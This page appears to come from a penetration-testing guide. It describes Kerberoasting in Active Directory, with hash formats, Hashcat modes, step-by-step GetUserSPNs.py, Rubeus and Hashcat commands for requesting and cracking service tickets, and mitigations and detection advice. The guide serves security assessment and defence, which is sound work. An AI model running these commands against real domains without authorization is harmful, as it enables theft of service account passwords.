[Home](../README.md) / [Active Directory](README.md) / Active Directory: Kerberos

# Kerberoasting

| Reference | Details |
|---|---|
| **Summary** | Any domain user can request a ticket encrypted with a service account's password. |
| **Impact** | Offline recovery of service account passwords, which often have high rights. |
| **Typical severity** | High |
| **CWE** | [CWE-521](https://cwe.mitre.org/data/definitions/521.html), [CWE-916](https://cwe.mitre.org/data/definitions/916.html) |
| **Tools** | GetUserSPNs.py, Rubeus, Hashcat |
| **Remediation** | Use group managed service accounts and AES encryption. |
| **Practice** | 2 step-by-step tests |

## What it is

A service ticket is encrypted with a key made from the password of the service account. Any domain user can request it and test passwords offline. Accounts with weak passwords and an SPN are at risk.

| Ticket starts with | Encryption | Hashcat mode |
|---|---|---|
| `$krb5tgs$23$` | RC4 | 13100 |
| `$krb5tgs$17$` | AES-128 | 19600 |
| `$krb5tgs$18$` | AES-256 | 19700 |

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Request tickets from Linux</b></summary>

**Goal:** Check the password strength of service accounts.

**Method:** List accounts with an SPN, request one ticket and test it offline.

**Steps**

1. List the accounts. The tool asks for the password:

```bash
GetUserSPNs.py -dc-ip DC_IP example.local/USER
```

2. Choose accounts by their group membership, then request a ticket:

```bash
GetUserSPNs.py -dc-ip DC_IP example.local/USER -request-user SERVICE_USER -outputfile ticket.txt
```

3. Test it offline:

```bash
hashcat -m 13100 ticket.txt wordlist.txt
```

</details>

<details>
<summary><b>Test 2: Request tickets from Windows</b></summary>

**Goal:** Run the same test from a domain host.

**Method:** Use Rubeus, and check the encryption type first.

**Steps**

1. Show statistics without requesting tickets:

```cmd
Rubeus.exe kerberoast /stats
```

2. Request a ticket for one user:

```cmd
Rubeus.exe kerberoast /user:SERVICE_USER /nowrap
```

3. Without tools, list SPNs with a Windows command:

```cmd
setspn.exe -Q */*
```

4. Report every privileged account with an SPN, even if its password is not found.

</details>

## Mitigation

- Use group managed service accounts, or passwords longer than 25 characters.
- Turn off RC4 after a compatibility check.
- Remove service accounts from privileged groups.
- Alert on many 4769 events from one user, especially with encryption type `0x17`.

---

Previous: [Enumeration with an account](07-credentialed-enumeration.md) | Next: [AS-REP roasting](09-as-rep-roasting.md)
